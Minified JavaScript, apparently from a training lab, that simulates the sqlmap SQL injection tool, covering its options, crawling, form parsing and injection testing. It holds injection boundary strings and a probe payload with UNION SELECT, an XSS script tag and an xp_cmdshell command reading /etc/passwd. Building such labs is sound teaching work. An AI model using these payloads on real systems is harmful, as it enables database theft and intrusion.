    -p TESTPARAMETER    Testable parameter(s)
    --dbms=DBMS         Force back-end DBMS to provided value
${e?`    --skip=SKIP         Skip testing for given parameter(s)
    --prefix=PREFIX     Injection payload prefix string
    --suffix=SUFFIX     Injection payload suffix string
    --tamper=TAMPER     Use given script(s) for tampering injection data
    --list-tampers      List the scripts
`:""}
  Detection:
    These options can be used to customize the detection phase

    --level=LEVEL       Level of tests to perform (1-5, default 1)
    --risk=RISK         Risk of tests to perform (1-3, default 1)
${e?`    --string=STRING     String to match when query is evaluated to True
    --not-string=TEXT   String to match when query is evaluated to False
    --regexp=REGEXP     Regexp to match when query is evaluated to True
    --code=CODE         HTTP code to match when query is evaluated to True
`:""}
  Techniques:
    --technique=TECH..  SQL injection techniques to use (default "BEUST")
${e?`    --time-sec=TIMESEC  Seconds to delay the DBMS response (default 5)
    --union-cols=UCOLS  Range of columns to test for UNION query SQL injection
    --second-url=URL    Resulting page URL searched for second-order response
`:""}
  Enumeration:
    These options can be used to enumerate the back-end database

    -b, --banner        Retrieve DBMS banner
    --current-user      Retrieve DBMS current user
    --current-db        Retrieve DBMS current database
    --is-dba            Detect if the DBMS current user is DBA
    --users             Enumerate DBMS users
    --passwords         Enumerate DBMS users password hashes
    --dbs               Enumerate DBMS databases
    --tables            Enumerate DBMS database tables
    --columns           Enumerate DBMS database table columns
    --schema            Enumerate DBMS schema
    --count             Retrieve number of entries for table(s)
    --dump              Dump DBMS database table entries
    --dump-all          Dump all DBMS databases tables entries
    --search            Search column(s), table(s) and/or database name(s)
    -D DB               DBMS database to enumerate
    -T TBL              DBMS database table(s) to enumerate
    -C COL              DBMS database table column(s) to enumerate
    --exclude-sysdbs    Exclude DBMS system databases when enumerating tables
    --where=DUMPWHERE   Use WHERE condition while table dumping
    --start=N --stop=N  First and last dump table entry to retrieve
    --sql-query=QUERY   SQL statement to be executed
    --sql-shell         Prompt for an interactive SQL shell
    --file-read=FILE    Read a file from the back-end DBMS file system

  General:
    --answers=ANSWERS   Set predefined answers (e.g. "follow=N")
    --batch             Never ask for user input, use the default behavior
    --crawl=DEPTH       Crawl the website starting from the target URL
    --forms             Parse and test forms on target URL
    --flush-session     Flush session files for current target
    --fresh-queries     Ignore query results stored in session file
    --output-dir=DIR    Custom output directory path

  Not simulated in this lab: --os-shell --os-cmd --file-write --os-pwn (they change
  the server of the client), -d, -g, --tor, --dns-domain, --eval
`,ka="would write files to the server of the client and run programs on it. This lab does not do that, and in a real test you need written permission for it first. Show the risk without harm: --is-dba, --current-user, --file-read, one harmless row with --dump -T ... --stop 1",Ta=[[1,"",""],[1,"'"," AND '[S]'='[S]"],[1,")"," AND ([N]=[N]"],[1,"')"," AND ('[S]'='[S]"],[1,"","-- [S]"],[2,"%'"," AND '[S]%'='[S]"],[2,"'"," AND '[S]' LIKE '[S]"],[2,"))"," AND (([N]=[N]"],[2,"'))"," AND (('[S]'='[S]"],[2,'"',' AND "[S]"="[S]'],[2,'")',' AND ("[S]"="[S]'],[2,"')"," AND ('[S]' LIKE '[S]"],[3,"'","-- [S]"],[3,"%'","-- [S]"],[3,"%')"," AND ('[S]%'='[S]"],[3,"')","-- [S]"],[3,"%')","-- [S]"],[3,")))"," AND ((([N]=[N]"],[4,'"',"-- [S]"],[4,"`","-- [S]"]],Ra={B:"boolean-based blind",E:"error-based",S:"stacked queries",T:"time-based blind",U:"UNION query"},nn=e=>[...ze(e)].map(t=>/[A-Za-z0-9\-_.~/()*,!]/.test(t)?t:"%"+t.charCodeAt(0).toString(16).toUpperCase().padStart(2,"0")).join(""),ei=e=>e.replace(/[\s\x00-\x1f#&]/g,t=>"%"+t.charCodeAt(0).toString(16).toUpperCase().padStart(2,"0")),Ss=e=>{try{return decodeURIComponent(e.replace(/\+/g," "))}catch{return e}};var zt=class extends Error{constructor(t){super("quit"),this.code=t}},Zt=class extends Error{};async function ti(e){let{o:t,rest:s}=lt(e.args.map(G=>G==="-hh"?"--hh":G),Sa,{abbrev:!0,on:(G,te,L)=>new ye(`Usage: python3 sqlmap [options]

sqlmap: error: ${G==="value"?`${te.length>1?"--":"-"}${te} option requires 1 argument`:G==="int"||G==="float"?`option ${te}: invalid ${G==="int"?"integer":"floating-point"} value: '${L}'`:G==="ambiguous"?`ambiguous option: ${te} (${L.map(K=>"--"+K).join(", ")}?)`:G==="novalue"?`${te} option does not take a value`:`no such option: ${te}`}`,2)});if(t.version)return e.out(lo+`
`),0;if(t.help||t.hh)return e.out(Ea(!!t.hh)),0;if(t["list-tampers"])return e.out(`[*] listing available tamper scripts

${Object.entries(Fs).sort().map(([G,te])=>`* ${G}.py - ${te[0]}`).join(`
`)}
`),0;let n=e.tty&&!t["disable-coloring"]?He:Object.fromEntries(Object.keys(He).map(G=>[G,""])),o=t.verbose??1,u=()=>Ze("%H:%M:%S",e.sh.now()),i={INFO:["grn",1],WARNING:["yel",1],ERROR:["red",0],CRITICAL:["bred",0],PAYLOAD:["cyn",3],DEBUG:["blu",2]},h="",q=(G,te,L)=>{o<i[G][1]||e.out(`[${n.cyn}${u()}${n.r}] [${n[i[G][0]]}${G}${n.r}] ${L?n.b:""}${te}${L?n.r:""}
`)},p=(G,te)=>q("INFO",G,te),S=G=>q("WARNING",G),m=G=>q("CRITICAL",G),P=new Set,O=G=>{P.has(G)||(P.add(G),S(G))},y=Object.fromEntries((t.answers??"").split(",").filter(G=>G.includes("=")).map(G=>[G.split("=")[0].trim().toLowerCase(),G.split("=")[1].trim()])),C=async(G,te,L,{free:K}={})=>{let d=`${G}${te?` [${te}]`:""} `,T=Object.keys(y).find(r=>G.toLowerCase().includes(r));if(T!==void 0||t.batch){let r=T!==void 0?y[T]:L;return e.out(`${n.b}${d}${n.r}${r}
`),K?r:String(r).toUpperCase()}let a=(await e.term.ask(d)).trim()||L;return K?a:String(a).toUpperCase()},N=async(G,te="Y")=>/^Y/.test(await C(G,te==="Y"?"Y/n":"y/N",te));e.out(`sqlmap {${lo}}

[!] legal disclaimer: use sqlmap only against systems whose owner has agreed in writing. You are responsible for what it does.

[*] starting @ ${u()} /${Ze("%Y-%m-%d",e.sh.now())}/

`);let Z=G=>(e.out(`
[*] ending @ ${u()} /${Ze("%Y-%m-%d",e.sh.now())}/

`),G);if(s.length)return m(`unhandled argument '${s[0]}'. Put an address with & or ; into quotes`),Z(1);for(let G of Object.keys(t)){if(va[G])return m(`--${G} ${ka}`),Z(1);if(xa.includes(G))return m(`--${G} is not simulated here`),Z(1)}let _=Math.max(1,Math.min(5,t.level??1)),x=Math.max(1,Math.min(3,t.risk??1));if(t.level!==void 0&&t.level!==_||t.risk!==void 0&&t.risk!==x)return m(`value for option '--${t.level!==_&&t.level!==void 0?"level":"risk"}' must be an integer value from range [1, ${t.level!==_&&t.level!==void 0?5:3}]`),Z(1);let U=(t.technique??"BEUST").toUpperCase();if(/[^BEUSTQ]/.test(U))return m("value for --technique must be a string composed by the letters B, E, U, S, T, and Q. Refer to the user's manual for details"),Z(1);if(t.dbms&&!sn(t.dbms.split(" ")[0])&&!sn(t.dbms))return m("you provided an unsupported back-end database management system. Supported here: MySQL, PostgreSQL, Microsoft SQL Server, Oracle, SQLite"),Z(1);let X=t.dbms?sn(t.dbms)??sn(t.dbms.split(" ")[0]):null,Y=(t.tamper??[]).flatMap(G=>G.split(",")).map(G=>G.trim().replace(/^.*\//,"").replace(/\.py$/,"")).filter(Boolean);for(let G of Y){if(!Fs[G])return m(`tamper script '${G}' does not exist. The list: sqlmap --list-tampers`),Z(1);p(`loading tamper module '${G}'`)}let H=[],F=(G,te,L=[],K)=>({url:/^https?:\/\//i.test(G)?G:"http://"+G,data:te??null,headers:L,method:K});if(t.requestfile){let G=xe(e,t.requestfile);if(G===null)return m(`specified HTTP request file '${t.requestfile}' does not exist`),Z(1);p(`parsing HTTP request from '${t.requestfile}'`);let te=ps(G);if(!te||!te.host)return m(`specified file '${t.requestfile}' does not contain a usable HTTP request (with parameters)`),Z(1);let L=/^https?:/i.test(te.target);H.push(F(L?te.target:`${t["force-ssl"]||/:443$/.test(te.host)?"https":"http"}://${te.host}${te.target}`,t.data??(te.body||null),te.headers.filter(([K])=>!/^(host|content-length|connection|accept-encoding)$/i.test(K)),te.method))}else if(t.bulkfile){let G=xe(e,t.bulkfile);if(G===null)return m(`the specified list of target URLs file '${t.bulkfile}' does not exist`),Z(1);H=Pe(G).map(te=>te.trim()).filter(te=>te&&te[0]!=="#").map(te=>F(te,t.data)),p(`parsing multiple targets list from '${t.bulkfile}'
`.trim())}else if(t.url)H.push(F(t.url,t.data));else return e.out(`Usage: python3 sqlmap [options]

sqlmap: error: missing a mandatory option (-u, -r, -m, --list-tampers, --version). Use -h for basic and -hh for advanced help
`),2;if(t["force-ssl"])for(let G of H)G.url=G.url.replace(/^http:/,"https:");let V=new Ht(e.sh.now),ne=null,J=ut(e.sh.now()+(t.url??"")),ce="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",Q=(G=4)=>J.str(G,ce),c=()=>J.int(1e3,9999),v=t["user-agent"]??(t["random-agent"]?"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0":`sqlmap/${lo} (https://sqlmap.org)`);t["random-agent"]&&p(`fetched random HTTP User-Agent header value '${v}' from file '/usr/share/sqlmap/data/txt/user-agents.txt'`);let E=new Ye(e,{via:"sqlmap",ua:null,proxy:t.proxy,insecure:!0,timeout:t.timeout??30,threads:Math.max(1,Math.min(10,t.threads??1)),delay:(t.delay??0)*1e3}),I={},b=0,$=e.sh.net.web.m,w=($.arsenalState??={}).sqlmap??=new Map,A=0,j=G=>{if(G instanceof ht)throw q("ERROR","user aborted"),Z(1),G;if(G instanceof zt)return Z(G.code);throw G};try{if(t.crawl){let G=H[0].url,te=Oe(G).host,L=new Set([G]),K=[];p(`starting crawler for target URL '${G}'`);let d=[G];for(let r=1;r<=Math.min(4,t.crawl)&&d.length;r++){p(`searching for links with depth ${r}`);let l=[];for(let f of d){let g=await E.follow({url:f,headers:[["User-Agent",v],...t.cookie?[["Cookie",t.cookie]]:[]]});if(!(!g.ok||!/html/.test(g.headers.get("content-type")??"html"))){for(let z of Et(g.text,"a")){let W=z.href&&Ve(f,z.href)?.split("#")[0];!W||Oe(W)?.host!==te||L.has(W)||L.size>300||t["crawl-exclude"]&&new RegExp(t["crawl-exclude"]).test(W)||/logout|signout/i.test(W)||(L.add(W),l.push(W))}if(t.forms)for(let z of _n(g.text))K.push(D(z,f))}}d=l}let T=r=>`${r.method??""}${r.url.split("?")[0]}?${(r.url.split("?")[1]??"").split("&").map(l=>l.split("=")[0]).sort()}|${(r.data??"").split("&").map(l=>l.split("=")[0]).sort()}`,a=new Map;for(let r of L)/\?.*=/.test(r)&&a.set(T(F(r)),F(r));for(let r of K)a.set(T(r),r);if(!a.size)return S("no usable links found (with GET parameters)"),Z(0);H=[...a.values()],p(`found a total of ${H.length} targets`)}else if(t.forms){let G=H[0];p("testing connection to the target URL");let te=await E.follow({url:G.url,headers:[["User-Agent",v],...t.cookie?[["Cookie",t.cookie]]:[]]});if(!te.ok)return ue(te,G.url),Z(1);p("searching for forms");let L=_n(te.text).map(K=>D(K,te.finalURL??G.url));if(!L.length)return m("there were no forms found at the given target URL"),Z(1);H=L}for(let G=0;G<H.length;G++){let te=H[G];if(H.length>1||t.forms){if(e.out(`[${G+1}/${H.length}] ${te.form?"Form":"URL"}:
${te.method??(te.data?"POST":"GET")} ${te.url}
${te.data?`POST data: ${te.data}
`:""}`),!await N(`do you want to test this ${te.form?"form":"URL"}?`))continue;if(te.form&&te.blank){let L=await C(`Edit ${te.data!==null?"POST":"GET"} data [default: ${te.data??te.url.split("?")[1]}] (Warning: blank fields detected):`,"","",{free:!0});if(L)te.data!==null?te.data=L:te.url=te.url.split("?")[0]+"?"+L;else if(await N("do you want to fill blank fields with random values?")){let K=d=>d.split("&").map(T=>/=$/.test(T)?T+Q():T).join("&");te.data!==null?te.data=K(te.data):te.url=`${te.url.split("?")[0]}?${K(te.url.split("?")[1]??"")}`}}}try{let L=await re(te);H.length===1&&(A=L)}catch(L){if(L instanceof Zt){H.length===1&&(A=1);continue}throw L}}}catch(G){return j(G)}return e.sh.note("sqlmap",w.size),Z(A);function D(G,te){let L=G.fields.filter(a=>!["submit","button","reset","file","image"].includes(a.type)&&(!["checkbox","radio"].includes(a.type)||a.checked)).map(a=>[a.name,a.value]),K=L.map(([a,r])=>`${encodeURIComponent(a)}=${encodeURIComponent(r)}`).join("&"),d=Ve(te,G.action||te)??te;return{...G.method==="POST"?F(d,K):F(d.split("?")[0]+"?"+K),form:!0,blank:L.some(a=>a[1]==="")}}function ue(G,te){let L=G.error,K=Oe(te)??{};m(L.code==="dns"?`host '${K.hostname}' does not exist`:L.code==="proxy"?"unable to connect to the proxy ('Connection refused')":L.code==="timeout"?`connection timed out to the target URL. sqlmap is going to retry the request(s)
[${u()}] [CRITICAL] connection timed out to the target URL`:`unable to connect to the target URL ('${L.code==="refused"?"Connection refused":L.text}')`)}async function re(G){let te=Oe(G.url);if(!te)throw m(`invalid target URL ('${G.url}')`),new Zt;let L=te.hostname,K=[...G.headers],d=(R,M)=>{K=K.filter(([pe])=>pe.toLowerCase()!==R.toLowerCase()),K.push([R,M])};for(let R of[...t.header??[],...(t.headers??"").split(/\\n|\n/)]){let M=R.indexOf(":");M>0&&d(R.slice(0,M).trim(),R.slice(M+1).trim())}t.cookie&&d("Cookie",t.cookie),t.referer&&d("Referer",t.referer),(t["user-agent"]||t["random-agent"]||!K.some(([R])=>/^user-agent$/i.test(R)))&&d("User-Agent",v),t["auth-cred"]&&d("Authorization",/^bearer$/i.test(t["auth-type"]??"")?`Bearer ${t["auth-cred"]}`:"Basic "+it(ze(t["auth-cred"])));let T=G.data,a=(t.method??G.method??(T!==null?"POST":"GET")).toUpperCase(),r=K.find(([R])=>/^content-type$/i.test(R))?.[1],l=null,f=G.url;/^https?:\/\/[^/]+\//.test(f)||(f=f.replace(/^(https?:\/\/[^/?]+)/,"$1/"));let g=[],z=R=>(R??"").includes("*"),W=!1,le=[z(f)&&"option '-u'",z(T)&&"option '--data'",K.some(([R,M])=>z(M)&&!/^(accept|user-agent)$/i.test(R))&&"option '--headers/--user-agent/--referer/--cookie'"].filter(Boolean);if(le.length){let R=await C(`custom injection marker ('*') found in ${le[0]}. Do you want to process it?`,"Y/n/q","Y");if(R[0]==="Q")throw new zt(0);W=R[0]==="Y"}if(W){let R=(M,pe,fe)=>{let me=M.split("*");for(let ge=0;ge<me.length-1;ge++){let we=/([^=&/;:,"'\s?]*)$/.exec(me[ge])[1];g.push({place:pe,name:`#${g.length+1}*`,value:Ss(we),set:(ke,be)=>fe(me.map((Se,Ae)=>Ae===ge?Se.slice(0,Se.length-we.length)+ke:Se).join(""),be)})}};z(f)&&(R(f,"URI",M=>({url:M})),f=f.replace(/\*/g,"")),z(T)&&(R(T,"(custom) POST",M=>({data:M})),g.forEach(M=>{M.place==="(custom) POST"&&(M.kind=/^\s*[[{]/.test(T)?"json":"form")}),T=T.replace(/\*/g,"")),K.forEach(([M,pe],fe)=>{z(pe)&&!/^accept$/i.test(M)&&(R(pe,"(custom) HEADER",me=>({header:[M,me]})),g.at(-1).kind="header",K[fe]=[M,pe.replace(/\*/g,"")])})}else{let[R,M]=[f.split("?")[0],f.includes("?")?f.slice(f.indexOf("?")+1):""],pe=ke=>ke.split(t["param-del"]??"&").filter(Boolean).map(be=>{let Se=be.indexOf("=");return Se<0?[be,null]:[be.slice(0,Se),be.slice(Se+1)]}),fe=ke=>ke.map(([be,Se])=>Se===null?be:`${be}=${Se}`).join(t["param-del"]??"&"),me=pe(M);if(me.forEach(([ke,be],Se)=>{be!==null&&g.push({place:"GET",name:Ss(ke),value:Ss(be),set:Ae=>({url:`${R}?${fe(me.map((Xe,De)=>De===Se?[Xe[0],Ae]:Xe))}`})})}),T!==null&&T!==""){if(/^\s*[[{]/.test(T)){try{l=JSON.parse(T)}catch{l=null}l&&!(await C("JSON data found in "+a+" body. Do you want to process it?","Y/n/q","Y")).startsWith("Y")&&(l=null)}if(l){let ke=(be,Se)=>{if(be&&typeof be=="object")for(let[Ae,Xe]of Object.entries(be))ke(Xe,[...Se,Ae]);else g.push({place:`(custom) ${a}`,name:`JSON ${Se.filter(Ae=>!/^\d+$/.test(Ae)).at(-1)??Se.at(-1)}`,short:String(Se.at(-1)),value:be===null?"":String(be),kind:"json",num:typeof be=="number",set:Ae=>{let Xe=structuredClone(l),De=Xe;for(let Be of Se.slice(0,-1))De=De[Be];return De[Se.at(-1)]=Ae,{data:JSON.stringify(Xe)}}})};ke(l,[])}else if(!/^\s*</.test(T)&&!/multipart/.test(r??"")){let ke=pe(T);ke.forEach(([be,Se],Ae)=>{Se!==null&&g.push({place:a==="GET"?"POST":a,name:Ss(be),value:Ss(Se),set:Xe=>({data:fe(ke.map((De,Be)=>Be===Ae?[De[0],Xe]:De))})})})}}let ge=K.find(([ke])=>/^cookie$/i.test(ke))?.[1];if(ge){let ke=ge.split(/;\s*/).filter(Boolean).map(be=>{let Se=be.indexOf("=");return[be.slice(0,Se),be.slice(Se+1)]});ke.forEach(([be,Se],Ae)=>g.push({place:"Cookie",name:be,value:Ss(Se),low:_<2,set:Xe=>({header:["Cookie",ke.map((De,Be)=>`${De[0]}=${Be===Ae?Xe:De[1]}`).join("; ")]})}))}let we=K.find(([ke])=>/^user-agent$/i.test(ke))?.[1];g.push({place:"User-Agent",name:"User-Agent",value:we,kind:"header",low:_<3,set:ke=>({header:["User-Agent",ke]})}),g.push({place:"Referer",name:"Referer",value:K.find(([ke])=>/^referer$/i.test(ke))?.[1]??G.url,kind:"header",low:_<3,set:ke=>({header:["Referer",ke]})}),_>=5&&g.push({place:"Host",name:"Host",value:te.host,kind:"header",set:ke=>({header:["Host",ke]})})}let ve=t.parameter?.split(",").map(R=>R.trim()),k=t.skip?.split(",").map(R=>R.trim())??[],ee=R=>R.short??R.name,ie=g.filter(R=>(ve?ve.some(M=>M===ee(R)||M===R.name||M.toLowerCase()===R.place.toLowerCase()):!R.low||W)&&!k.includes(ee(R))&&t["csrf-token"]!==ee(R)),he=null,de=null,Ue=R=>{let M=K;R&&(M=[...M.filter(([fe])=>fe.toLowerCase()!==R[0].toLowerCase()),R]);let pe=ne?V.header(f,{}):null;if(pe){let fe=M.find(([we])=>/^cookie$/i.test(we)),me=(fe?.[1]??"").split(/;\s*/).map(we=>we.split("=")[0]),ge=pe.split("; ").filter(we=>!me.includes(we.split("=")[0])).join("; ");ge&&(M=[...M.filter(we=>we!==fe),["Cookie",fe?`${fe[1]}; ${ge}`:ge]])}return M},Ee={follow:null},je=async(R={},M={})=>{let pe=R.data??T,fe=R.url??f,me=Ue(R.header);if(t["csrf-token"]){let be=await E.follow({url:t["csrf-url"]??f,headers:Ue()});if(be.ok){for(let Be of be.headers.all("set-cookie"))V.set(Be,f);be.headers.all("set-cookie").length&&(ne??=!0);let Xe=t["csrf-token"],De=[...Et(be.text,"input"),...Et(be.text,"meta")].find(Be=>Be.name===Xe);if(de=De?.value??De?.content??/"?\b(?:csrf|token)\w*"?\s*[:=]\s*"([^"]+)"/i.exec(be.text)?.[1]??de,!de)throw m(`anti-CSRF token '${Xe}' can't be found at '${t["csrf-url"]??f}'`),new zt(1)}let Se=t["csrf-token"].replace(/[.*+?^${}()|[\]\\]/g,"\\$&"),Ae=Xe=>Xe.replace(new RegExp(`((?:^|[?&])${Se}=)[^&]*`),`$1${nn(de??"").replace(/\$/g,"$$$$")}`);pe&&(pe=l?pe.replace(new RegExp(`("${Se}"\\s*:\\s*")[^"]*`),`$1${de}`):Ae(pe)),fe=Ae(fe),me=Ue(R.header)}pe!==null&&!me.some(([be])=>/^content-type$/i.test(be))&&(me=[...me,["Content-Type",l?"application/json":"application/x-www-form-urlencoded; charset=utf-8"]]),me=[["Cache-Control","no-cache"],...me,...me.some(([be])=>/^accept$/i.test(be))?[]:[["Accept","*/*"]]],Y.includes("xforwardedfor")&&me.push(["X-Forwarded-For",`${J.int(11,200)}.${J.int(1,250)}.${J.int(1,250)}.${J.int(1,250)}`]);let ge={method:a,url:fe,body:pe??"",headers:me},we=await E.send(ge);if(!we.ok){if(we.error.code!=="timeout"&&++b>2&&!M.first)throw ue(we,f),new zt(1);return we}if(b=0,we.status>=400&&(I[we.status]=(I[we.status]??0)+1),ne!==!1&&!t["drop-set-cookie"]&&ne)for(let be of we.headers.all("set-cookie"))V.set(be,f);if(t["second-url"]){let be=await E.send({url:t["second-url"],headers:me.filter(([Se])=>!/^content-type$/i.test(Se))});return be.ms+=we.ms,be}let ke=we.status>=300&&we.status<400&&we.headers.get("location");if(ke&&!t["ignore-redirects"]){let be=Ve(fe,ke);if(Ee.follow===null&&/^https?:/.test(be??"")){if(P.has("redir"))return we;P.add("redir"),Ee.follow=await N(`got a ${we.status} redirect to '${be}'. Do you want to follow?`),Ee.follow&&pe!==null&&await N("redirect is a result of a POST request. Do you want to resend original POST data to a new location?","N")}if(Ee.follow&&/^https?:/.test(be??"")){let Se=we.ms,Ae=await E.send({url:be,headers:me.filter(([Xe])=>!/^content-type$/i.test(Xe))});if(Ae.ok)return Ae.ms+=Se,Ae.via=we.status,Ae}}return we},Ke=(R,M,pe)=>{let fe=ws(R.text)+(R.headers?.get("location")?`
Location: ${R.headers.get("location")}`:"");if(t["text-only"]&&(fe=fe.replace(/<(script|style)[\s\S]*?<\/\1>|<[^>]+>/gi," ")),t.titles&&(fe=/<title>([^<]*)/i.exec(fe)?.[1]??""),M){let me=fe.length;if(pe)for(let ge of new Set([pe,nn(pe),encodeURIComponent(pe),encodeURIComponent(pe).replace(/%20/g,"+"),pe.trim(),pe.toUpperCase(),pe.toLowerCase()]))ge.length>3&&(fe=fe.split(ge).join(""));pe&&fe.length!==me&&!P.has("refl")&&pe!==M.value&&(P.add("refl"),S("reflective value(s) found and filtering out")),M.value&&(fe=fe.split(M.value).join(""))}return fe.replace(/[0-9a-f]{32,}/gi,"").replace(/\s+/g," ")},vt=R=>R.split(/<[^>]*>|\n/).map(M=>M.trim()).filter(Boolean),bt=(R,M)=>{if(R===M)return 1;let pe=vt(R),fe=vt(M),me=new Map;for(let we of pe)me.set(we,(me.get(we)??0)+1);let ge=0;for(let we of fe)me.get(we)>0&&(me.set(we,me.get(we)-1),ge++);return pe.length+fe.length?2*ge/(pe.length+fe.length):1},cn=R=>{let M=!1,pe=R;for(let fe of Y)pe=Fs[fe][1](pe,J),M||=!!Fs[fe][2];return[pe,M]},Es=0,Tt=async(R,M,{base:pe,show:fe=!0}={})=>{let[me,ge]=cn(M),we=`${pe??R.value}${me}`;fe&&q("PAYLOAD",we);let ke=we;R.kind==="json"?ke=ge?Ss(we):we:R.kind==="header"?ke=we.replace(/[\r\n]/g," "):R.place==="Cookie"?(he===null&&/[^\w.-]/.test(we)&&(he=await N("do you want to URL encode cookie values (implementation specific)?")),ke=he===!1?we.replace(/;/g,"%3B"):ge?ei(we):nn(we)):ke=ge?ei(we):nn(we);let be=R.set(ke);R.kind==="json"&&R.place==="(custom) POST"&&R.name[0]==="#"&&(be=R.set(JSON.stringify(we).slice(1,-1)));let Se=E.n,Ae=await je(be);return!Ae.ok&&Ae.error.code!=="timeout"&&(Ae=await je(be)),Es+=E.n-Se,{x:Ae,ok:Ae.ok,status:Ae.status,ms:Ae.ms,full:we,get text(){return this._t??=Ae.ok?Ke(Ae,R,we):""},get page(){return this._p??=Ae.ok?ws(Ae.text)+[...Ae.headers].map(([De,Be])=>`
${De}: ${Be}`).join(""):""}}},cs=`${t["output-dir"]?e.abs(t["output-dir"]):e.who.home+"/.local/share/sqlmap/output"}/${L}`,un=R=>`${a} ${te.scheme}://${te.host}${te.path}|${R.place}|${R.name}`;if(t["flush-session"]){p("flushing session file");for(let R of[...w.keys()])R.includes(`://${te.host}/`)&&w.delete(R)}let Rt=ie.map(R=>[R,w.get(un(R))]).filter(R=>R[1]),ct=X??Rt[0]?.[1].dbms??null,Lt=()=>We[ct],Pn=()=>Lt()?.name;Rt.length&&Rt[0][1].dbms&&p(`resuming back-end DBMS '${We[Rt[0][1].dbms].name.toLowerCase()}' `),p("testing connection to the target URL");let yt=await je({},{first:!0});if(!yt.ok)throw ue(yt,f),new Zt;if(yt.status===401&&!(t["ignore-code"]??"").split(",").includes("401"))throw m("not authorized, try to provide right HTTP authentication type and valid credentials (401). If this is intended, try to rerun by providing a valid value for option '--ignore-code'"),Bs(),new Zt;if(yt.status===404&&!(t["ignore-code"]??"").split(",").includes("404")&&(m("page not found (404)"),!Rt.length))throw Bs(),new Zt;yt.status>=400&&![401,404].includes(yt.status)&&S(`the web server responded with an HTTP error code (${yt.status}) which could interfere with the results of the tests`);let Un=yt.headers.all("set-cookie");if(Un.length&&ne===null&&!t["drop-set-cookie"]){let R=Un.map(pe=>pe.split(";")[0]).map(pe=>{let[fe,...me]=pe.split("="),ge=me.join("=");return`${fe}=${ge.length>13?`${ge.slice(0,11)}...${ge.slice(-10)}`:ge}`}),M=K.find(([pe])=>/^cookie$/i.test(pe));if(ne=await N(M?"you provided a HTTP Cookie header value, while target URL provides its own cookies within HTTP Set-Cookie header which intersect with yours. Do you want to merge them in further requests?":`you have not declared cookie(s), while server wants to set its own ('${R.join(";")}'). Do you want to use those`),ne)for(let pe of Un)V.set(pe,f)}if(!ie.length&&!Rt.length)throw g.some(R=>["GET","POST","URI"].includes(R.place)||R.kind)?m(ve?"all testable parameters you provided are not present within the given request data":"no parameter(s) found for testing in the provided data (e.g. GET parameter 'id' in 'www.site.com/index.php?id=1'). You are advised to rerun with '--forms --crawl=2'"):m("no parameter(s) found for testing in the provided data (e.g. GET parameter 'id' in 'www.site.com/index.php?id=1'). You are advised to rerun with '--forms --crawl=2'"),Bs(),new Zt;if(!g.some(R=>!["User-Agent","Referer","Host","Cookie"].includes(R.place))&&_<2&&!ve&&!Rt.length)throw m("no parameter(s) found for testing in the provided data (e.g. GET parameter 'id' in 'www.site.com/index.php?id=1'). You are advised to rerun with '--forms --crawl=2'"),new Zt;if(!Rt.length){p("checking if the target is protected by some kind of WAF/IPS");let R=`${c()} AND 1=1 UNION ALL SELECT 1,NULL,'<script>alert("XSS")<\/script>',table_name FROM information_schema.tables WHERE 2>1--/**/; EXEC xp_cmdshell('cat ../../../etc/passwd')#`,M=await je({url:`${f}${f.includes("?")?"&":"?"}${Q()}=${nn(R)}`});if(!M.ok||M.status!==yt.status&&M.status>=400||M.status===yt.status&&bt(Ke(M),Ke(yt))<.5){let pe=M.ok?Ks.find(([,,fe])=>fe(M)):null;if(m("heuristics detected that the target is protected by some kind of WAF/IPS"),pe&&m(`WAF/IPS identified as '${pe[0]}${pe[1]==="fictional"?"":` (${pe[1]})`}'`),!await N("are you sure that you want to continue with further target testing?"))throw new zt(0);Y.length||S("please consider usage of tamper scripts (option '--tamper')")}}Rt.length||p("testing if the target URL content is stable");let Oi=Rt.length?yt:await je(),Ci=Ke(yt),ji=Ke(Oi),vo=Ci===ji;if(!Rt.length)if(vo)p("target URL content is stable");else{S("target URL content is not stable (i.e. content differs). sqlmap will base the page comparison on a sequence matcher. If no dynamic nor injectable parameters are detected, or in case of junk results, refer to user's manual paragraph 'Page comparison'");let R=await C("how do you want to proceed?","(C)ontinue/(s)tring/(r)egex/(q)uit","C");if(R[0]==="Q")throw new zt(0);R[0]==="S"&&(t.string=await C("please enter value for parameter 'string':","","",{free:!0})),R[0]==="R"&&(t.regexp=await C("please enter value for parameter 'regexp':","","",{free:!0}))}let _t=[];for(let[R,M]of Rt)R.value=M.orig??R.value,_t.push({p:R,...M});if(!Rt.length)for(let R of ie){let M=`${R.place==="URI"?"URI":R.place} parameter '${R.name}'`,pe=Ke(yt,R,null),fe=Je=>Je.ok&&Je.status===yt.status&&(vo?Je.text===pe:bt(Je.text,pe)>=.97);["User-Agent","Referer","Host"].includes(R.place)?p(`testing if parameter '${R.name}' is dynamic`):p(`testing if ${M} is dynamic`);let me=await Tt(R,"",{base:String(c()),show:!1});me.ok&&!fe(me)?p(`${M} appears to be dynamic`):S(`${M} does not appear to be dynamic`);let ge=null,we=[...J.str(10,`'"().,`)].join(""),ke=await Tt(R,`'${we}"`,{show:!1}),be=ke.ok&&/invalid literal for int|must be of the type int|NumberFormatException|is not a valid integer|Input string was not in a correct format|could not convert string to|cannot be parsed as an? int/i.exec(ke.page);for(let[Je,nt]of Object.entries(We))if(ke.ok&&nt.errors.test(ke.page)){ge=Je;break}if(be&&!ge){let Je=/possible integer casting detected/;if(S(`heuristic (basic) test shows that ${M} might not be SQL injectable`),/^\d+$/.test(R.value)&&await N(`possible integer casting detected (e.g. '$${ee(R)}=intval($_REQUEST["${ee(R)}"])') at the back-end web application. Do you want to skip those kind of cases (and save scanning time)?`,"N"))continue}else ge?p(`heuristic (basic) test shows that ${M} might be SQL injectable (possible DBMS: '${We[ge].name}')`,!0):ke.ok&&ke.status>=500&&yt.status<500?p(`heuristic (basic) test shows that ${M} might be SQL injectable`,!0):S(`heuristic (basic) test shows that ${M} might not be SQL injectable`);let Se=`'${Q(3)}<'">${Q(3)}`,Ae=await Tt(R,Se,{show:!1});if(Ae.ok&&Ae.x.text.includes(Se)&&!/json/.test(Ae.x.headers.get("content-type")??"")&&p(`heuristic (XSS) test shows that ${M} might be vulnerable to cross-site scripting (XSS) attacks`,!0),t.smart&&!ge){p(`skipping ${M}`);continue}p(`testing for SQL injection on ${M}`);let Xe=X??ge,De=!1;ge&&!X&&(await N(`it looks like the back-end DBMS is '${We[ge].name}'. Do you want to skip test payloads specific for other DBMSes?`)?(_<5||x<3)&&(De=await N(`for the remaining tests, do you want to include all tests for '${We[ge].name}' 